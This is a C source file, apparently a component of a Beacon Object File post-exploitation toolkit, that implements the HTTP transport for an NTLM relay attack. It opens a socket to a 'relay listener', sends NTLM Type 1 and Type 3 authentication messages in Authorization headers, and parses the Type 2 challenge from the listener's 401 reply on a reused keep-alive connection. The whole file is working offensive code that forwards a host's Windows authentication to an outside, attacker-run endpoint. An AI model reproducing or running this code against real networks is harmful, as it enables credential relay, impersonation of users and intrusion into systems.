#include "bof_dfr.h"
#include "bof_output.h"
#include "bof_util.h"
#include "ntlm_relay_http.h"
#include "ntlm_relay_message.h"

#define RCG_HTTP_HEADER_LIMIT 16384
#define RCG_HTTP_BODY_LIMIT   1048576
#define RCG_HTTP_TIMEOUT_MS   10000

static int ascii_lower(int value)
{
    if (value >= 'A' && value <= 'Z')
        return value - 'A' + 'a';
    return value;
}

static BOOL equal_ci(const char *left, const char *right, size_t length)
{
    size_t index;

    for (index = 0; index < length; index++) {
        if (!left[index] || !right[index] ||
            ascii_lower((unsigned char)left[index]) !=
                ascii_lower((unsigned char)right[index]))
            return FALSE;
    }
    return TRUE;
}

static BOOL append_text(
    char *buffer,
    size_t capacity,
    size_t *offset,
    const char *text)
{
    size_t length = bof_strlen(text);

    if (*offset > capacity || length >= capacity - *offset)
        return FALSE;
    dg_memcpy(buffer + *offset, text, length);
    *offset += length;
    buffer[*offset] = '\0';
    return TRUE;
}

static BOOL send_all(SOCKET socket_handle, const char *buffer, size_t length)
{
    size_t offset = 0;

    while (offset < length) {
        int sent = send_(socket_handle, buffer + offset,
                         (int)(length - offset), 0);
        if (sent == SOCKET_ERROR || sent == 0)
            return FALSE;
        offset += (size_t)sent;
    }
    return TRUE;
}

static BOOL header_complete(const char *buffer, size_t length)
{
    return length >= 4 && buffer[length - 4] == '\r' &&
           buffer[length - 3] == '\n' && buffer[length - 2] == '\r' &&
           buffer[length - 1] == '\n';
}

static const char *find_header_value(
    const char *headers, size_t headers_length, const char *name,
    size_t name_length, const char **value_end)
{
    const char *cursor = headers;
    const char *end = headers + headers_length;

    while (cursor < end) {
        const char *line_end = cursor;
        while (line_end + 1 < end &&
               !(line_end[0] == '\r' && line_end[1] == '\n'))
            line_end++;
        if (line_end == cursor || line_end + 1 >= end)
            break;
        if ((size_t)(line_end - cursor) >= name_length &&
            equal_ci(cursor, name, name_length)) {
            const char *value = cursor + name_length;
            while (value < line_end && (*value == ' ' || *value == '\t'))
                value++;
            *value_end = line_end;
            return value;
        }
        cursor = line_end + 2;
    }
    return NULL;
}

static BOOL consume_response_body(
    SOCKET socket_handle, const char *headers, size_t headers_length)
{
    const char *value_end;
    const char *value;
    size_t remaining = 0;
    char discard[512];

    /* This client needs to reuse the connection for NTLM Type 3. */
    value = find_header_value(headers, headers_length,
                              "Transfer-Encoding:", 18, &value_end);
    if (value)
        return FALSE; /* Unsupported framing must not desynchronize the socket. */

    value = find_header_value(headers, headers_length,
                              "Content-Length:", 15, &value_end);
    if (value) {
        if (value == value_end || *value < '0' || *value > '9')
            return FALSE;
        while (value < value_end && *value >= '0' && *value <= '9') {
            remaining = remaining * 10 + (size_t)(*value++ - '0');
            if (remaining > RCG_HTTP_BODY_LIMIT)
                return FALSE;
        }
        while (value < value_end && (*value == ' ' || *value == '\t'))
            value++;
        if (value != value_end)
            return FALSE;
    } else {
        /* An HTTP/1.0 response without framing may use EOF as its body
         * boundary, which cannot be reused for the NTLM Type 3 request. */
        if (headers_length >= 8 && equal_ci(headers, "HTTP/1.0", 8))
            return FALSE;
        value = find_header_value(headers, headers_length,
                                  "Connection:", 11, &value_end);
        if (value && (size_t)(value_end - value) == 5 &&
            equal_ci(value, "close", 5))
            return FALSE;
    }

    while (remaining) {
        int received = recv_(socket_handle, discard,
                             (int)(remaining < sizeof(discard) ?
                                   remaining : sizeof(discard)), 0);
        if (received == SOCKET_ERROR || received == 0)
            return FALSE;
        remaining -= (size_t)received;
    }
    return TRUE;
}

static BOOL receive_headers(
    SOCKET socket_handle,
    char **headers,
    size_t *headers_length,
    int *http_status)
{
    char *buffer;
    size_t length = 0;

    buffer = (char *)dg_malloc(RCG_HTTP_HEADER_LIMIT + 1);
    if (!buffer)
        return FALSE;

    while (length < RCG_HTTP_HEADER_LIMIT) {
        /* Read only headers; body bytes must remain on the socket to be drained. */
        int received = recv_(socket_handle, buffer + length, 1, 0);
        if (received == SOCKET_ERROR || received == 0)
            break;
        length += (size_t)received;
        if (header_complete(buffer, length))
            break;
    }

    if (!header_complete(buffer, length)) {
        dg_free(buffer);
        return FALSE;
    }

    buffer[length] = '\0';
    if (length < 12 || !equal_ci(buffer, "HTTP/", 5) || buffer[8] != ' ' ||
        buffer[9] < '0' || buffer[9] > '9' ||
        buffer[10] < '0' || buffer[10] > '9' ||
        buffer[11] < '0' || buffer[11] > '9') {
        dg_free(buffer);
        return FALSE;
    }

    *http_status = (buffer[9] - '0') * 100 +
                   (buffer[10] - '0') * 10 +
                   (buffer[11] - '0');
    *headers = buffer;
    *headers_length = length;
    return TRUE;
}

static BOOL extract_ntlm_token(
    const char *headers,
    size_t headers_length,
    BYTE **token,
    ULONG *token_length)
{
    static const char header_name[] = "WWW-Authenticate:";
    const char *cursor = headers;
    const char *end = headers + headers_length;

    while (cursor < end) {
        const char *line_end = cursor;
        const char *value;
        const char *encoded;
        const char *encoded_end;
        size_t encoded_length;
        size_t decoded_capacity;
        size_t decoded_length;
        BYTE *decoded;

        while (line_end + 1 < end &&
               !(line_end[0] == '\r' && line_end[1] == '\n'))
            line_end++;
        if (line_end == cursor)
            break;

        if ((size_t)(line_end - cursor) > sizeof(header_name) - 1 &&
            equal_ci(cursor, header_name, sizeof(header_name) - 1)) {
            value = cursor + sizeof(header_name) - 1;
            while (value < line_end && (*value == ' ' || *value == '\t'))
                value++;
            if (line_end - value > 5 && equal_ci(value, "NTLM ", 5)) {
                encoded = value + 5;
                encoded_end = encoded;
                while (encoded_end < line_end &&
                       *encoded_end != ' ' && *encoded_end != '\t' &&
                       *encoded_end != ',')
                    encoded_end++;
                encoded_length = (size_t)(encoded_end - encoded);
                decoded_capacity = encoded_length / 4 * 3 + 3;
                decoded = (BYTE *)dg_malloc(decoded_capacity);
                if (!decoded)
                    return FALSE;
                decoded_length = rcg_base64_decode(
                    encoded, encoded_length, decoded, decoded_capacity);
                if (!decoded_length || decoded_length > 0xffffffffu) {
                    dg_free(decoded);
                    return FALSE;
                }
                *token = decoded;
                *token_length = (ULONG)decoded_length;
                return TRUE;
            }
        }
        cursor = line_end + 2;
    }
    return FALSE;
}

static BOOL build_request(
    const RCG_NTLM_HTTP_CONTEXT *context,
    const BYTE *token,
    ULONG token_length,
    char **request,
    size_t *request_length)
{
    size_t encoded_capacity = rcg_base64_encoded_size(token_length) + 1;
    size_t capacity;
    size_t offset = 0;
    char port_text[12];
    char *encoded;
    char *buffer;

    if (encoded_capacity <= 1)
        return FALSE;
    encoded = (char *)dg_malloc(encoded_capacity);
    if (!encoded)
        return FALSE;
    if (!rcg_base64_encode(token, token_length, encoded, encoded_capacity)) {
        bof_secure_zero(encoded, encoded_capacity);
        dg_free(encoded);
        return FALSE;
    }

    bof_uint_to_str(port_text, sizeof(port_text), context->port);
    capacity = bof_strlen(context->path) + bof_strlen(context->host) +
               bof_strlen(port_text) + bof_strlen(encoded) + 128;
    buffer = (char *)dg_malloc(capacity);
    if (!buffer) {
        bof_secure_zero(encoded, encoded_capacity);
        dg_free(encoded);
        return FALSE;
    }
    buffer[0] = '\0';

    if (!append_text(buffer, capacity, &offset, "GET ") ||
        !append_text(buffer, capacity, &offset, context->path) ||
        !append_text(buffer, capacity, &offset, " HTTP/1.1\r\nHost: ") ||
        !append_text(buffer, capacity, &offset, context->host) ||
        !append_text(buffer, capacity, &offset, ":") ||
        !append_text(buffer, capacity, &offset, port_text) ||
        !append_text(buffer, capacity, &offset,
                     "\r\nAuthorization: NTLM ") ||
        !append_text(buffer, capacity, &offset, encoded) ||
        !append_text(buffer, capacity, &offset,
                     "\r\nConnection: keep-alive\r\n"
                     "Content-Length: 0\r\n\r\n")) {
        bof_secure_zero(buffer, capacity);
        dg_free(buffer);
        bof_secure_zero(encoded, encoded_capacity);
        dg_free(encoded);
        return FALSE;
    }

    bof_secure_zero(encoded, encoded_capacity);
    dg_free(encoded);
    *request = buffer;
    *request_length = offset;
    return TRUE;
}

static BOOL connect_listener(
    RCG_NTLM_HTTP_CONTEXT *context,
    const char *host,
    unsigned short port)
{
    WSADATA winsock_data;
    struct addrinfo hints;
    struct addrinfo *addresses = NULL;
    struct addrinfo *address;
    char port_text[12];

    if (WSAStartup_(MAKEWORD(2, 2), &winsock_data) != 0)
        return FALSE;
    context->winsock_started = TRUE;

    dg_memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    hints.ai_protocol = IPPROTO_TCP;
    bof_uint_to_str(port_text, sizeof(port_text), port);

    if (getaddrinfo_(host, port_text, &hints, &addresses) != 0)
        return FALSE;

    for (address = addresses; address; address = address->ai_next) {
        DWORD timeout = RCG_HTTP_TIMEOUT_MS;
        SOCKET candidate = socket_(address->ai_family, address->ai_socktype,
                                   address->ai_protocol);
        if (candidate == INVALID_SOCKET)
            continue;

        setsockopt_(candidate, SOL_SOCKET, SO_RCVTIMEO,
                    (const char *)&timeout, sizeof(timeout));
        setsockopt_(candidate, SOL_SOCKET, SO_SNDTIMEO,
                    (const char *)&timeout, sizeof(timeout));
        if (connect_(candidate, address->ai_addr,
                     (int)address->ai_addrlen) == 0) {
            context->socket = candidate;
            break;
        }
        closesocket_(candidate);
    }

    freeaddrinfo_(addresses);
    return context->socket != INVALID_SOCKET;
}

void rcg_ntlm_http_init(RCG_NTLM_HTTP_CONTEXT *context)
{
    if (!context)
        return;
    dg_memset(context, 0, sizeof(*context));
    context->socket = INVALID_SOCKET;
}

void rcg_ntlm_http_close(RCG_NTLM_HTTP_CONTEXT *context)
{
    if (!context)
        return;
    if (context->socket != INVALID_SOCKET) {
        closesocket_(context->socket);
        context->socket = INVALID_SOCKET;
    }
    if (context->winsock_started) {
        WSACleanup_();
        context->winsock_started = FALSE;
    }
}

BOOL rcg_ntlm_http_negotiate(
    RCG_NTLM_HTTP_CONTEXT *context,
    const char *host,
    unsigned short port,
    const char *path,
    const BYTE *type1,
    ULONG type1_length,
    BYTE **type2,
    ULONG *type2_length)
{
    char *request = NULL;
    size_t request_length = 0;
    char *headers = NULL;
    size_t headers_length = 0;
    int status = 0;
    BOOL result = FALSE;

    if (!context || !host || !host[0] || !path || path[0] != '/' ||
        !type1 || !type1_length || !type2 || !type2_length)
        return FALSE;

    context->host = host;
    context->path = path;
    context->port = port;
    if (!connect_listener(context, host, port)) {
        bof_error("[!] Could not connect to relay listener %s:%u\n",
                  host, (unsigned int)port);
        goto cleanup;
    }
    if (!build_request(context, type1, type1_length,
                       &request, &request_length) ||
        !send_all(context->socket, request, request_length) ||
        !receive_headers(context->socket, &headers, &headers_length, &status)) {
        bof_error("[!] HTTP NTLM negotiate exchange failed\n");
        goto cleanup;
    }
    if (status != 401) {
        bof_error("[!] Relay listener returned HTTP %d instead of 401\n",
                  status);
        goto cleanup;
    }
    if (!extract_ntlm_token(headers, headers_length, type2, type2_length)) {
        bof_error("[!] Relay listener response did not contain an NTLM challenge\n");
        goto cleanup;
    }
    if (!consume_response_body(context->socket, headers, headers_length)) {
        bof_error("[!] Relay listener sent an unsupported or incomplete HTTP body\n");
        goto cleanup;
    }
    result = TRUE;

cleanup:
    if (headers)
        dg_free(headers);
    if (request)
    {
        bof_secure_zero(request, request_length);
        dg_free(request);
    }
    if (!result)
        rcg_ntlm_http_close(context);
    return result;
}

BOOL rcg_ntlm_http_authenticate(
    RCG_NTLM_HTTP_CONTEXT *context,
    const BYTE *type3,
    ULONG type3_length,
    int *http_status)
{
    char *request = NULL;
    size_t request_length = 0;
    char *headers = NULL;
    size_t headers_length = 0;
    BOOL result = FALSE;

    if (!context || context->socket == INVALID_SOCKET ||
        !type3 || !type3_length || !http_status)
        return FALSE;
    if (!build_request(context, type3, type3_length,
                       &request, &request_length) ||
        !send_all(context->socket, request, request_length) ||
        !receive_headers(context->socket, &headers, &headers_length,
                         http_status)) {
        bof_error("[!] HTTP NTLM authenticate exchange failed\n");
        goto cleanup;
    }
    result = TRUE;

cleanup:
    if (headers)
        dg_free(headers);
    if (request)
    {
        bof_secure_zero(request, request_length);
        dg_free(request);
    }
    return result;
}
